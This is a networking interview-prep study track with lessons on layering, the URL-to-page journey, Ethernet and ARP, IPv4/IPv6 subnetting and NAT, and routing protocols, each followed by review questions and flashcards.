# Map of this track
<!-- mins: 4 | tags: networks, overview -->

Every backend system is a set of programs talking over a network. When an interviewer asks "what happens when you type a URL" or "why is this API slow", they are checking whether you can see through the abstraction to the wires, packets, and protocols underneath.

This track builds that picture from the bottom up, then climbs back to the things you touch daily: HTTP, TLS, auth, and web security.

## The one-sentence model

A network moves bytes from a process on one machine to a process on another machine, through many intermediate devices, none of which fully trust or understand each other. Each protocol solves exactly one slice of that problem.

## How the lessons are grouped

| Block | Lessons | Question it answers |
|---|---|---|
| Foundations | Layering, the URL journey | How do all the pieces fit together? |
| Local delivery | Physical and data link | How does a frame reach the next box on the same wire? |
| Global delivery | IP, routing, DNS | How does a packet find a machine anywhere on Earth? |
| Transport | UDP, TCP, congestion control | How do two processes get a reliable (or fast) byte pipe? |
| Web | HTTP/1.1, caching, HTTP/2, HTTP/3 | How do browsers and servers exchange documents and APIs? |
| Security | TLS, hashing, auth, web attacks | How do we keep it private, authentic, and safe? |
| Architecture | Real-time, API styles, load balancers, CDNs | How are production systems wired? |
| Practice | Troubleshooting tools, rapid-fire | Can I debug and answer under pressure? |

## How to read this track

Read the layering lesson and the URL lesson first. They are the skeleton; every later lesson hangs a detail on them.

When you meet a protocol, always ask three questions: what problem does it solve, what does it assume from the layer below, and what does it promise to the layer above. If you can answer those, you understand the protocol.

## What interviewers actually test

At SDE-1/SDE-2 level, networks questions cluster around a small set of topics:

- The URL-to-page journey, with as much depth as you can give.
- TCP vs UDP, the handshake, TIME_WAIT, flow vs congestion control.
- HTTP methods, status codes, idempotency, caching headers.
- HTTPS and TLS: what the certificate proves, why the handshake looks the way it does.
- Auth: cookies vs JWT, OAuth 2.0, and common mistakes.
- Web security: CORS, CSRF, XSS, SQL injection.
- System-design glue: load balancers, CDNs, WebSockets, REST vs gRPC.

## A note on numbers

Memorise a few numbers because they anchor reasoning: Ethernet MTU is 1500 bytes, an IPv4 address is 32 bits, IPv6 is 128 bits, a port is 16 bits, TCP and IP headers are each at least 20 bytes, and light in fibre travels roughly 200,000 km/s, about 5 ms per 1000 km one way.

### Check yourself
- What three questions should you ask about any protocol? :: What problem it solves, what it assumes from the layer below, and what it promises to the layer above.
- Which two lessons form the skeleton of this track? :: The layering (OSI vs TCP/IP) lesson and the "what happens when you type a URL" lesson.
- Roughly how long does light take to cross 1000 km of fibre? :: About 5 ms one way (fibre carries light at roughly 200,000 km/s).

### Flashcards
- Ethernet MTU :: 1500 bytes of payload per frame.
- Size of an IPv4 vs IPv6 address :: IPv4 is 32 bits; IPv6 is 128 bits.
- Size of a TCP/UDP port number :: 16 bits, so 0 to 65535.
- Minimum TCP header and IPv4 header sizes :: 20 bytes each (without options).
- Speed of light in fibre, rule of thumb :: About 200,000 km/s, roughly 5 ms per 1000 km one way.

# Layering: OSI vs TCP/IP and encapsulation
<!-- mins: 9 | tags: networks, osi, tcp-ip, encapsulation -->

## The problem

Sending a web page across the planet involves voltage on copper, radio waves, light in fibre, addressing, routing, retransmission, encryption, and HTML. If one program had to handle all of that, every change to Wi-Fi would require rewriting browsers.

Layering splits the job so each layer solves one problem and only talks to the layer directly above and below it. Wi-Fi can change without touching HTTP, and HTTP can change without touching Wi-Fi.

## Analogy: posting a letter

You write a letter (application data). You put it in an envelope with the recipient's name and flat number (transport: which process). The post office puts it in a bag labelled with the destination city (network: which machine). A truck carries the bag to the next sorting centre (link: the next hop). Each worker only reads their own label.

## The two models

| # | OSI layer | Job | Unit of data | Examples | Device |
|---|---|---|---|---|---|
| 7 | Application | Meaning of the data for the app | Message / data | HTTP, DNS, SMTP, SSH | L7 load balancer, API gateway |
| 6 | Presentation | Encoding, compression, encryption | Data | TLS (loosely), JPEG, UTF-8 | - |
| 5 | Session | Dialogue setup and teardown | Data | RPC sessions, NetBIOS | - |
| 4 | Transport | Process-to-process delivery | Segment (TCP) / datagram (UDP) | TCP, UDP, QUIC | L4 load balancer, firewall |
| 3 | Network | Host-to-host delivery across networks | Packet | IP, ICMP | Router |
| 2 | Data link | Delivery to the next device on the same link | Frame | Ethernet, Wi-Fi (802.11), ARP | Switch, bridge, NIC |
| 1 | Physical | Bits as signals | Bits | Cables, radio, fibre | Hub, repeater, cable |

The OSI model (7 layers) is a teaching reference. The internet actually runs on the TCP/IP model, which merges layers:

```text
OSI                      TCP/IP
7 Application  \
6 Presentation  >------  Application   (HTTP, TLS, DNS)
5 Session      /
4 Transport    -------   Transport     (TCP, UDP)
3 Network      -------   Internet      (IP, ICMP)
2 Data link    \
1 Physical     /------   Link          (Ethernet, Wi-Fi)
```

Many textbooks use a 5-layer hybrid that keeps Physical separate from Link. If an interviewer says "layer 4" or "layer 7", they are using OSI numbering.

## Encapsulation

Going down the stack on the sender, each layer wraps the data from above with its own header (and the link layer also adds a trailer). Going up on the receiver, each layer strips its header and hands the payload upward.

```text
Application:                 [ HTTP request bytes ]
Transport:          [TCP hdr][ HTTP request bytes ]                  = segment
Network:     [IP hdr][TCP hdr][ HTTP request bytes ]                 = packet
Link: [Eth hdr][IP hdr][TCP hdr][ HTTP request bytes ][FCS]          = frame
Physical:    0101110010100... (signal on the wire)
```

Each header answers one question:

- Ethernet header: which device on this local link (destination MAC), and what is inside (EtherType, e.g. IPv4).
- IP header: which machine anywhere (destination IP), how many hops left (TTL), what is inside (protocol number: 6 = TCP, 17 = UDP).
- TCP header: which process (port), where this data fits in the byte stream (sequence number).

## Which device reads what

- Hub (L1): repeats bits out of every port. No addressing, everyone hears everything. Obsolete.
- Switch (L2): reads destination MAC and forwards the frame only out of the right port.
- Router (L3): reads destination IP, picks the next hop, and builds a brand-new frame for the next link.
- L4 load balancer / firewall: reads IP and port.
- L7 load balancer / proxy: reads the HTTP request itself (path, headers, cookies).

A key consequence: at every router hop, the L2 frame (MAC addresses) is replaced, but the L3 packet (IP addresses) stays the same end to end, except where NAT rewrites it.

## Worked example: a 1000-byte HTTP body

The application hands 1000 bytes to TCP. TCP adds a 20-byte header (1020). IP adds 20 bytes (1040). Ethernet adds a 14-byte header and 4-byte FCS (1058 bytes on the wire, plus preamble). The 1040-byte IP packet fits within the 1500-byte MTU, so it goes in one frame.

If the body were 3000 bytes, TCP would split it into segments of at most MSS = 1500 - 20 - 20 = 1460 bytes, so 1460 + 1460 + 80.

## Pitfalls

- Layers are a model, not a law. TLS sits between TCP and HTTP and does not fit cleanly in OSI. QUIC implements transport inside UDP in user space.
- "Switches are L2, routers are L3" is the classic rule, but L3 switches exist that route in hardware.
- Encapsulation is not encryption. Headers are just prepended bytes, readable by anyone on the path unless TLS or similar protects the payload.

### Interview angle

Expect "explain the OSI model" or "what layer does X work at". Name the layer, its unit, a protocol, and a device. A strong follow-up is to mention that the internet runs on TCP/IP and that OSI numbering survives mainly in phrases like "L4 vs L7 load balancer".

### Check yourself
- Name the OSI layers from 1 to 7. :: Physical, Data link, Network, Transport, Session, Presentation, Application.
- What is the unit of data at layers 2, 3, and 4? :: Frame (L2), packet (L3), segment for TCP or datagram for UDP (L4).
- What changes and what stays the same as a packet crosses a router? :: The L2 frame and MAC addresses are rebuilt per hop; the IP addresses stay the same (unless NAT rewrites them).
- How do the 7 OSI layers map to the 4 TCP/IP layers? :: OSI 5-7 become Application, 4 is Transport, 3 is Internet, 1-2 become Link.
- What is the TCP MSS on a standard Ethernet link? :: 1460 bytes: 1500 MTU minus 20 bytes IP and 20 bytes TCP header.

### Flashcards
- Hub vs switch vs router :: Hub repeats bits to all ports (L1); switch forwards frames by MAC (L2); router forwards packets by IP between networks (L3).
- Encapsulation :: Each layer wraps the payload from above with its own header on the way down; the receiver strips them on the way up.
- IP protocol numbers for TCP and UDP :: 6 for TCP, 17 for UDP.
- Why layering exists :: So each layer solves one problem and can change independently of the others.
- TCP/IP model layers :: Link, Internet, Transport, Application.
- Where TLS sits in practice :: Between TCP and the application protocol (HTTP); it does not fit cleanly in OSI.

# What happens when you type a URL and press Enter
<!-- mins: 12 | tags: networks, dns, tcp, tls, http, browser -->

## Why this question matters

This is the most common networks interview question because it touches every layer. There is no single right answer; the depth you choose shows your understanding. Below is the full journey for `https://shop.example.com/cart?id=7`.

## Step 0: Parse the input

The browser decides whether you typed a URL or a search term. If a URL, it parses it:

```text
https://shop.example.com:443/cart?id=7#top
scheme  host             port path query fragment
```

The port defaults to 443 for https and 80 for http. The fragment (`#top`) is never sent to the server; it is used only by the browser.

If the domain is on the HSTS list (preloaded, or remembered from an earlier `Strict-Transport-Security` header), the browser upgrades `http://` to `https://` internally, avoiding an insecure first request.

## Step 1: Check caches before the network

A service worker registered for the site may answer the request directly. Otherwise, if the HTTP cache has a fresh copy of the resource, the browser uses it and makes no network request at all.

## Step 2: DNS resolution (name to IP)

The browser needs an IP address for `shop.example.com`. It checks, in order:

1. The browser's own DNS cache.
2. The operating system cache, and the hosts file.
3. The configured recursive resolver (from your router, ISP, or 8.8.8.8 / 1.1.1.1).

If the resolver has no cached answer, it walks the hierarchy: a root server says "ask the .com servers", a .com TLD server says "ask example.com's nameservers", and the authoritative nameserver returns the A (IPv4) or AAAA (IPv6) record. Each answer is cached for its TTL.

DNS queries usually travel over UDP port 53, one round trip per hop of the walk.

## Step 3: Get the first packet out of your machine

Your machine compares the destination IP with its own subnet. A public IP is not local, so the packet must go to the default gateway (your router). To build an Ethernet or Wi-Fi frame, the OS needs the gateway's MAC address; it uses ARP to look it up (usually already cached).

At your home router, NAT rewrites your private source IP (e.g. 192.168.1.10) to the public IP and remembers the mapping. Then routers across ISPs forward the packet hop by hop using longest-prefix-match routing tables, with BGP deciding the paths between networks.

## Step 4: TCP three-way handshake (1 RTT)

The browser opens a TCP connection to port 443:

```text
Client                          Server
  | --- SYN (seq=x) ------------> |
  | <-- SYN-ACK (seq=y,ack=x+1) - |
  | --- ACK (ack=y+1) ----------> |   connection established
```

This costs one round trip before any data flows. Browsers reuse connections (keep-alive) to avoid paying it again.

## Step 5: TLS 1.3 handshake (1 RTT)

Over the new TCP connection the client sends ClientHello: supported cipher suites, a fresh Diffie-Hellman key share, SNI (the hostname, so the server picks the right certificate), and ALPN (e.g. `h2` for HTTP/2).

The server replies with ServerHello plus its key share, then its certificate, a signature proving it holds the certificate's private key, and Finished. Both sides derive the same symmetric keys. The browser verifies the certificate chain to a trusted root CA and checks the hostname matches.

With HTTP/3 over QUIC, steps 4 and 5 merge into a single round trip over UDP.

## Step 6: Send the HTTP request

```text
GET /cart?id=7 HTTP/2
:authority: shop.example.com
user-agent: Mozilla/5.0 ...
accept: text/html
cookie: session=abc123
accept-encoding: gzip, br
```

The request is encrypted by TLS, split into TCP segments, wrapped in IP packets and frames.

## Step 7: The server side

The packet usually hits a CDN edge or a load balancer first. A CDN may serve cached content immediately. Otherwise, an L7 load balancer terminates TLS (or passes it through), chooses a healthy backend, and forwards the request.

A reverse proxy or API gateway may handle auth, rate limits, and routing. The application server parses the request, validates the session cookie, queries caches and databases, renders HTML or JSON, and returns a response:

```text
HTTP/2 200
content-type: text/html; charset=utf-8
content-encoding: br
cache-control: private, max-age=0
set-cookie: ...
```

## Step 8: The browser renders

1. Parse HTML into the DOM tree. Parsing is incremental: the browser starts as bytes arrive.
2. Discover subresources (CSS, JS, images, fonts) and fetch them, often on the same HTTP/2 connection. Each may need its own DNS + TCP + TLS if on a different origin.
3. Parse CSS into the CSSOM. CSS is render-blocking; synchronous scripts block parsing.
4. Run JavaScript, which may modify the DOM and make API calls.
5. Combine DOM + CSSOM into the render tree, compute layout (positions and sizes), paint pixels, and composite layers on the GPU.

## Worked latency budget

Assume RTT = 50 ms, nothing cached, server takes 30 ms:

| Step | Cost |
|---|---|
| DNS (resolver already caches .com) | ~1 RTT to resolver + authoritative lookup, say 60 ms |
| TCP handshake | 50 ms |
| TLS 1.3 handshake | 50 ms |
| HTTP request and first byte | 50 ms + 30 ms server |
| Total time to first byte | ~240 ms |

On a repeat visit with cached DNS and a reused connection, time to first byte can drop to 80 ms. That is why connection reuse, CDNs (smaller RTT), and HTTP/3 (fewer handshakes) matter so much.

## Pitfalls

- Saying "DNS uses TCP". It uses UDP by default, falling back to TCP for large responses and zone transfers.
- Forgetting that the fragment is not sent, or that HTTPS needs a separate handshake after TCP (with TLS 1.2 it was 2 RTTs).
- Saying the browser "downloads the page then renders". Parsing and fetching are pipelined.

### Interview angle

Structure your answer: name each stage in one sentence first, then ask "which part should I go deeper on?". Common follow-ups: how DNS caching works, why the TLS handshake is needed, what a load balancer does, what makes the page render faster, and what changes with HTTP/2 and HTTP/3.

### Check yourself
- List the main stages from Enter to pixels. :: URL parse and HSTS, cache check, DNS, ARP/route to gateway, TCP handshake, TLS handshake, HTTP request, server processing (CDN/LB/app/DB), response, parse DOM/CSSOM, run JS, layout, paint, composite.
- Which part of a URL is never sent to the server? :: The fragment (everything after `#`).
- Where does the OS look before asking the recursive resolver? :: Browser DNS cache, then OS cache and the hosts file.
- How many round trips before the first HTTP byte is sent on a fresh HTTPS connection with TLS 1.3 over TCP? :: Two: one for the TCP handshake, one for TLS 1.3 (plus DNS if not cached).
- What does SNI tell the server? :: The hostname the client wants, so the server can present the right certificate when it hosts many domains on one IP.

### Flashcards
- HSTS :: A header (`Strict-Transport-Security`) telling browsers to always use HTTPS for a domain; preload lists bake it into browsers.
- Why the browser needs ARP for a remote site :: To find the MAC address of the default gateway, since remote IPs are reached via the router.
- ALPN :: TLS extension where client and server agree on the application protocol (e.g. h2, http/1.1) during the handshake.
- Critical rendering path :: HTML to DOM, CSS to CSSOM, render tree, layout, paint, composite.
- Why CSS is render-blocking :: The browser cannot paint correctly until it knows styles, so it waits for the CSSOM.
- Cost of DNS + TCP + TLS 1.3 on a cold HTTPS visit :: Roughly 1 RTT each for TCP and TLS, plus DNS lookup time, before the request even leaves.

# Physical and data link: MAC, Ethernet, switches, ARP, VLANs
<!-- mins: 9 | tags: networks, ethernet, mac, arp, vlan -->

## The problem

IP addresses tell you which machine on the internet. But a packet physically travels one link at a time: laptop to Wi-Fi access point, switch to router. On each link, you need a way to say "this frame is for that specific network card". That is the data link layer's job.

## Physical layer in one paragraph

Layer 1 turns bits into signals: voltages on copper (Ethernet over twisted pair), light pulses in fibre, or radio waves (Wi-Fi, cellular). It defines connectors, speeds, and encoding, but knows nothing about addresses. A hub is a pure layer-1 device: it repeats every incoming signal on every port.

## MAC addresses

Every network interface has a 48-bit MAC address, written as six hex bytes: `3c:22:fb:9a:10:4e`. The first 24 bits (the OUI) identify the manufacturer; the last 24 are assigned by the vendor.

MAC addresses are flat, not hierarchical. Knowing a MAC tells you nothing about where the device is, which is why they cannot be used for global routing. They only matter within one local network (one broadcast domain).

The broadcast MAC `ff:ff:ff:ff:ff:ff` means "every device on this link". Modern OSes randomise MAC addresses on Wi-Fi for privacy.

## The Ethernet frame

```text
| Preamble 8B | Dst MAC 6B | Src MAC 6B | EtherType 2B | Payload 46-1500B | FCS 4B |
```

- EtherType says what is inside: `0x0800` IPv4, `0x86DD` IPv6, `0x0806` ARP.
- The payload maximum of 1500 bytes is the MTU.
- FCS is a CRC-32 checksum. A frame with a bad FCS is silently dropped; Ethernet does not retransmit. Recovery is TCP's job.

## How a switch works

A switch has a MAC address table mapping MAC to port. It learns by watching source addresses:

1. A frame arrives on port 3 from MAC A. The switch records "A is on port 3".
2. It looks up the destination MAC B. If known, it forwards only out of B's port.
3. If unknown (or broadcast), it floods the frame out of every port except the incoming one.
4. Entries age out (typically after about 5 minutes) so moved devices are relearned.

Each switch port is its own collision domain, and modern full-duplex links have no collisions at all. But all ports of a switch are in the same broadcast domain: a broadcast reaches everyone.

## ARP: from IP to MAC

Your laptop knows it wants to reach 192.168.1.1 (the gateway), but Ethernet needs a MAC. ARP (Address Resolution Protocol) bridges the two.

```text
Laptop 192.168.1.10 broadcasts:
  "Who has 192.168.1.1? Tell 192.168.1.10"   (dst MAC ff:ff:ff:ff:ff:ff)
Router replies, unicast:
  "192.168.1.1 is at 3c:22:fb:9a:10:4e"
Laptop caches the mapping (ARP cache) for a few minutes.
```

Crucial rule: for a destination outside your subnet, you never ARP for the destination itself. You ARP for the default gateway and send the frame to the gateway's MAC, with the final destination's IP in the IP header.

A gratuitous ARP is an unsolicited announcement ("192.168.1.50 is at my MAC"), used after IP changes and for failover of a virtual IP between two machines.

ARP has no authentication. In ARP spoofing, an attacker on the LAN claims to be the gateway, so victims send their traffic through the attacker. TLS protects the content even then; switch features like Dynamic ARP Inspection mitigate it. IPv6 replaces ARP with NDP (Neighbor Discovery Protocol) using ICMPv6.

## VLANs

A VLAN splits one physical switch into several logical ones. Ports in VLAN 10 (say, engineering) and VLAN 20 (guests) cannot exchange frames directly; each VLAN is a separate broadcast domain.

- 802.1Q adds a 4-byte tag to the frame containing a 12-bit VLAN ID (1 to 4094 usable).
- An access port belongs to one VLAN and sends untagged frames to the end device.
- A trunk port carries many VLANs between switches, with tagged frames.
- Traffic between VLANs must go through a router or L3 switch, where firewall rules can apply.

Why bother: smaller broadcast domains, isolation for security, and grouping by function rather than by physical location.

## Worked example: two machines on the same switch

Host A (10.0.0.5) pings host B (10.0.0.9) on the same /24 for the first time.

1. A sees 10.0.0.9 is in its subnet, so it ARPs for B directly. The switch floods the broadcast.
2. The switch learns A's port. B replies unicast; the switch learns B's port and forwards the reply to A.
3. A sends the ICMP echo in a frame addressed to B's MAC; the switch forwards it only to B's port.

## Pitfalls

- MAC addresses do not cross routers. After each L3 hop, source and destination MACs are those of the current link's endpoints.
- A switch does not "know" IPs (unless it is an L3 switch). It only reads MAC addresses.
- MTU mismatches cause hard-to-debug hangs: small requests work, large responses stall.

### Interview angle

"How does ARP work?" and "what is the difference between a hub, switch, and router?" are standard. A good follow-up to anticipate: "if I ping a server in another country, whose MAC address is in my frame?" Answer: the default gateway's.

### Check yourself
- How does a switch build its MAC address table? :: By recording the source MAC of each incoming frame against the port it arrived on.
- What does a switch do with a frame for an unknown destination MAC? :: Floods it out of all ports except the incoming one.
- When you send to an IP outside your subnet, whose MAC goes in the destination field? :: The default gateway's MAC, found via ARP.
- What does a VLAN create, and how do VLANs talk to each other? :: A separate broadcast domain on shared hardware; inter-VLAN traffic must go through a router or L3 switch.

### Flashcards
- MAC address size and structure :: 48 bits; first 24 bits are the vendor OUI, last 24 are vendor-assigned.
- ARP :: Resolves an IPv4 address to a MAC address on the local link using a broadcast request and unicast reply.
- Gratuitous ARP :: Unsolicited ARP announcement of one's own IP-to-MAC mapping, used after IP changes and for virtual-IP failover.
- ARP spoofing :: Attacker sends fake ARP replies to impersonate another host (often the gateway) and intercept LAN traffic.
- 802.1Q tag :: 4-byte tag in an Ethernet frame carrying a 12-bit VLAN ID; used on trunk ports.
- Collision domain vs broadcast domain :: Each switch port is its own collision domain; all ports in a VLAN share one broadcast domain; routers separate broadcast domains.
- EtherType values to know :: 0x0800 IPv4, 0x86DD IPv6, 0x0806 ARP.
- What replaces ARP in IPv6 :: NDP (Neighbor Discovery Protocol), built on ICMPv6.

# IP addressing: IPv4, subnetting, CIDR, NAT, DHCP, IPv6
<!-- mins: 12 | tags: networks, ip, subnetting, cidr, nat, dhcp, ipv6 -->

## The problem

MAC addresses are flat, so a router would need an entry for every device on Earth. IP addresses are hierarchical: the first part says which network, the rest says which host inside it. Routers only need to know about networks, not individual hosts, just as the postal system routes by country and city before street.

## IPv4 addresses

An IPv4 address is 32 bits, written as four decimal octets: `192.168.10.77`. That gives about 4.3 billion addresses, which ran out in the 2010s; NAT and IPv6 are the two responses.

Every address has a network part and a host part. The split is given by a prefix length (`/24`) or an equivalent subnet mask (`255.255.255.0`): the first 24 bits are network, the last 8 are host.

## Classes (historical)

Before 1993, the first bits fixed the split:

| Class | First octet | Default mask | Use |
|---|---|---|---|
| A | 1-126 | /8 | Huge networks |
| B | 128-191 | /16 | Medium |
| C | 192-223 | /24 | Small |
| D | 224-239 | - | Multicast |
| E | 240-255 | - | Reserved |

127.0.0.0/8 is loopback. Classes wasted space: an organisation needing 300 hosts got a class B with 65,534. CIDR replaced them.

## CIDR

Classless Inter-Domain Routing allows any prefix length. `203.0.113.0/22` is a block of 2^(32-22) = 1024 addresses. CIDR also enables route aggregation: an ISP can advertise one /16 instead of 256 separate /24s, keeping internet routing tables manageable.

Formulas for a /n block:

- Total addresses = 2^(32-n).
- Usable hosts = 2^(32-n) - 2, because the first address is the network address and the last is the broadcast address. (Exceptions: /31 for point-to-point links uses both; /32 is a single host.)

## Worked example: subnet math

Given `192.168.10.77/26`, find the network, broadcast, and usable range.

1. /26 means 26 network bits, so 6 host bits. Mask: `255.255.255.192` (the last octet is 11000000 = 192).
2. Block size in the last octet = 256 - 192 = 64. Blocks start at 0, 64, 128, 192.
3. 77 falls in the block starting at 64.
4. Network: `192.168.10.64`. Broadcast: `192.168.10.127`. Usable: `.65` to `.126`, which is 62 hosts.

Second example: are `172.16.5.10/20` and `172.16.18.3/20` in the same subnet? A /20 has 12 host bits, so the third octet moves in blocks of 16 (0-15, 16-31, ...). 5 is in 0-15, 18 is in 16-31. Different subnets, so traffic between them must go through a router.

Third example: split `10.0.0.0/24` into 4 equal subnets. Borrow 2 bits, giving /26s: `10.0.0.0/26`, `10.0.0.64/26`, `10.0.0.128/26`, `10.0.0.192/26`, each with 62 usable hosts.

Cloud note: AWS reserves 5 addresses in every subnet, so a /24 gives 251 usable IPs there.

## Private ranges and special addresses

RFC 1918 private ranges are not routed on the public internet and can be reused by every organisation:

- `10.0.0.0/8`
- `172.16.0.0/12` (172.16.0.0 to 172.31.255.255)
- `192.168.0.0/16`

Others to know: `127.0.0.0/8` loopback, `169.254.0.0/16` link-local (self-assigned when DHCP fails), `100.64.0.0/10` carrier-grade NAT, and `0.0.0.0` meaning "this host / any address" (a server listening on 0.0.0.0 accepts connections on all interfaces).

## NAT and PAT

NAT lets many private hosts share one public IP. The common form, PAT (port address translation, or NAT overload), rewrites the source IP and source port of outgoing packets and keeps a translation table:

```text
Inside                    Router rewrites to          Destination
192.168.1.10:51000  --->  203.0.113.5:40001  --->  93.184.216.34:443
192.168.1.11:51000  --->  203.0.113.5:40002  --->  93.184.216.34:443
Replies to 203.0.113.5:40002 are mapped back to 192.168.1.11:51000
```

Consequences:

- Outbound connections work; unsolicited inbound connections fail because there is no table entry. This is why home machines cannot easily host servers and why peer-to-peer apps need NAT traversal (STUN, TURN).
- NAT gives some accidental protection, but it is not a firewall.
- Port forwarding adds a static entry to allow inbound traffic to one internal host.

## DHCP

How does a laptop get an IP when it joins Wi-Fi? DHCP, over UDP (server port 67, client port 68), in four steps called DORA:

1. Discover: client broadcasts "any DHCP servers?" (it has no IP yet, so source is 0.0.0.0).
2. Offer: server offers an IP, mask, gateway, DNS servers, and lease time.
3. Request: client broadcasts that it accepts this offer (so other servers know).
4. Acknowledge: server confirms. The client uses the address until the lease expires, renewing at about half the lease.

## IPv6 basics

- 128-bit addresses, written as eight groups of four hex digits: `2001:0db8:0000:0000:0000:ff00:0042:8329`.
- Leading zeros in a group can be dropped, and one run of all-zero groups can be replaced by a double colon: `2001:db8::ff00:42:8329`. The double colon may appear only once.
- Loopback is `::1`. Link-local addresses start with `fe80`. A typical LAN subnet is a /64.
- No broadcast; multicast is used instead. ARP is replaced by NDP.
- Hosts can self-configure with SLAAC (stateless address autoconfiguration) from router advertisements, or use DHCPv6.
- The address space is so large that NAT is unnecessary; every device can have a global address, with firewalls providing the protection.
- Routers do not fragment IPv6 packets; only the source does, after path MTU discovery.

## Pitfalls

- Forgetting to subtract 2 for network and broadcast when counting usable hosts.
- Thinking private IPs are "secure". They are simply not routable from outside.
- Confusing the mask and the wildcard. `/26` is `255.255.255.192`, not `.64`.

### Interview angle

You may be asked to compute a subnet live, explain why NAT breaks inbound connections, or design VPC subnets (e.g. a /16 VPC split into public and private /24s per availability zone). Practise the block-size method until it takes seconds.

### Check yourself
- What are the network, broadcast, and usable range for 10.1.1.200/27? :: /27 means block size 32; 200 falls in 192-223, so network 10.1.1.192, broadcast 10.1.1.223, usable .193 to .222 (30 hosts).
- How many usable hosts are in a /20? :: 2^12 - 2 = 4094.
- What are the three RFC 1918 private ranges? :: 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16.
- Why does PAT block unsolicited inbound connections? :: The router only knows where to send replies that match an existing translation entry created by an outbound packet.
- Name the four DHCP steps. :: Discover, Offer, Request, Acknowledge (DORA).

### Flashcards
- Usable hosts in a /n IPv4 subnet :: 2^(32-n) - 2 (network and broadcast addresses excluded).
- Mask for /26 :: 255.255.255.192, block size 64.
- CIDR :: Classless addressing with any prefix length; enables efficient allocation and route aggregation.
- PAT / NAT overload :: Many private hosts share one public IP by rewriting source IP and port and tracking mappings in a table.
- 169.254.0.0/16 :: IPv4 link-local range; a host self-assigns from it when DHCP fails.
- IPv6 address size and loopback :: 128 bits; loopback is `::1`.
- IPv6 zero compression rule :: A single run of all-zero groups can be replaced by a double colon, only once per address.
- DHCP ports :: UDP 67 for the server, UDP 68 for the client.

# Routing: tables, longest prefix match, BGP, OSPF, TTL, ICMP
<!-- mins: 10 | tags: networks, routing, bgp, ospf, icmp -->

## The problem

A packet leaves your home router with a destination IP somewhere in the world. No single device knows the full path. Routing is how each router independently decides "which neighbour should get this packet next", so that the sum of local decisions forms a working global path.

## Analogy

Road signs at junctions. Each sign does not show the whole route to Mumbai; it only says "Mumbai: take this exit". Following each sign in turn gets you there. Routers are junctions, and the routing table is the set of signs.

## The routing table

Every host and router has one. Each entry says: for destinations in this prefix, send to this next hop via this interface.

```text
Destination        Next hop        Interface  Metric
0.0.0.0/0          203.0.113.1     eth0       100     (default route)
10.0.0.0/8         10.255.0.1      eth1       10
10.20.0.0/16       10.255.0.2      eth1       10
10.20.30.0/24      direct          eth2       0
```

Forwarding a packet:

1. Find all entries whose prefix contains the destination IP.
2. Choose the most specific one: the longest prefix.
3. Decrement TTL, rebuild the L2 frame for the outgoing link (ARP for the next hop's MAC), and send.

## Worked example: longest prefix match

Destination `10.20.30.45` with the table above:

- Matches `0.0.0.0/0` (everything matches), `10.0.0.0/8`, `10.20.0.0/16`, and `10.20.30.0/24`.
- The longest is /24, so it is delivered directly on eth2.

Destination `10.20.99.1` matches /0, /8, and /16, so it goes to 10.255.0.2. Destination `8.8.8.8` matches only the default route, so it goes to the ISP.

Longest prefix match lets operators express "send everything in 10/8 that way, except this specific /16, which goes over here".

## Static vs dynamic routing

- Static routes are typed in by an administrator. Simple and predictable, but they do not react to failures. Fine for a home router's default route.
- Dynamic routing protocols let routers exchange reachability information and recompute paths when links fail.

## Interior vs exterior protocols

The internet is a network of about 75,000+ autonomous systems (AS), each a network under one administration (an ISP, a cloud provider, a large company), identified by an AS number.

OSPF (Open Shortest Path First) is an interior gateway protocol used inside one AS. It is link-state: every router floods the state of its links, so all routers share the same map of the network, and each runs Dijkstra's shortest-path algorithm on it. It converges fast and uses link costs (often based on bandwidth). RIP is an older distance-vector alternative that uses hop count and converges slowly.

BGP (Border Gateway Protocol) is the exterior protocol that glues ASes together, running over TCP port 179. It is a path-vector protocol: each route advertisement carries the list of ASes it passes through, which prevents loops. BGP chooses paths by policy (business relationships, cost, preferences), not just by shortest distance.

BGP is the internet's trust-based backbone. Misconfigurations or hijacks (an AS wrongly announcing prefixes it does not own) can divert or black-hole traffic for large parts of the internet; the 2021 Facebook outage started when its BGP routes were withdrawn, making its DNS servers unreachable. RPKI is the mechanism for cryptographically validating route origins.

## TTL: preventing infinite loops

Every IPv4 packet carries an 8-bit TTL (IPv6 calls it hop limit). The sender sets it (commonly 64 or 128), each router decrements it by one, and a router that decrements it to zero drops the packet and sends an ICMP Time Exceeded message back to the source. Without TTL, a routing loop would make packets circle forever.

## ICMP

ICMP is the network layer's error and diagnostics protocol, carried inside IP (protocol number 1). Key messages:

| Type | Meaning | Used by |
|---|---|---|
| 8 / 0 | Echo request / echo reply | ping |
| 11 | Time exceeded (TTL hit 0) | traceroute |
| 3 | Destination unreachable (with codes like port unreachable, fragmentation needed) | error reporting, path MTU discovery |

Traceroute sends probes with TTL = 1, 2, 3, and so on. Each router where the TTL expires reveals itself with a Time Exceeded message, mapping the path hop by hop.

Path MTU discovery: a sender sets the Don't Fragment bit; a router whose next link has a smaller MTU drops the packet and replies "fragmentation needed" with the right size. Blocking all ICMP at a firewall breaks this, causing the classic "small requests work, large ones hang" bug.

## Pitfalls

- Thinking the router with the "best metric" wins first. Longest prefix match comes first; metrics only break ties between routes of equal prefix length.
- Thinking packets of one connection always take the same path. Usually they do (routers hash flows to paths for ECMP load balancing), but IP guarantees nothing; TCP handles any reordering.
- Treating ICMP as optional. Blocking it entirely breaks path MTU discovery and debugging.

### Interview angle

Typical questions: "how does a router decide where to send a packet?" (longest prefix match), "difference between OSPF and BGP?" (interior link-state vs exterior path-vector, policy-driven), "how does traceroute work?" (TTL plus ICMP Time Exceeded). Mentioning that BGP misconfiguration causes real outages shows practical awareness.

### Check yourself
- Destination 10.20.30.45 matches 10.0.0.0/8, 10.20.0.0/16, and 0.0.0.0/0. Which wins? :: 10.20.0.0/16, the longest (most specific) matching prefix.
- What happens when a router decrements TTL to 0? :: It drops the packet and sends an ICMP Time Exceeded (type 11) message to the source.
- How does traceroute discover each hop? :: It sends probes with increasing TTL; each router where TTL expires replies with ICMP Time Exceeded, revealing its address.
- What is the key difference between OSPF and BGP? :: OSPF is a link-state protocol inside one AS choosing shortest paths with Dijkstra; BGP is a path-vector protocol between ASes choosing paths by policy.

### Flashcards
- Longest prefix match :: Routers pick the routing entry with the most specific (longest) prefix that contains the destination IP.
- Default route :: 0.0.0.0/0, matches every destination; used when nothing more specific matches.
- Autonomous system (AS) :: A network under one administrative control with its own routing policy, identified by an AS number.
- BGP transport and port :: Runs over TCP port 179.
- OSPF algorithm :: Link-state flooding plus Dijkstra shortest path on the shared topology map.
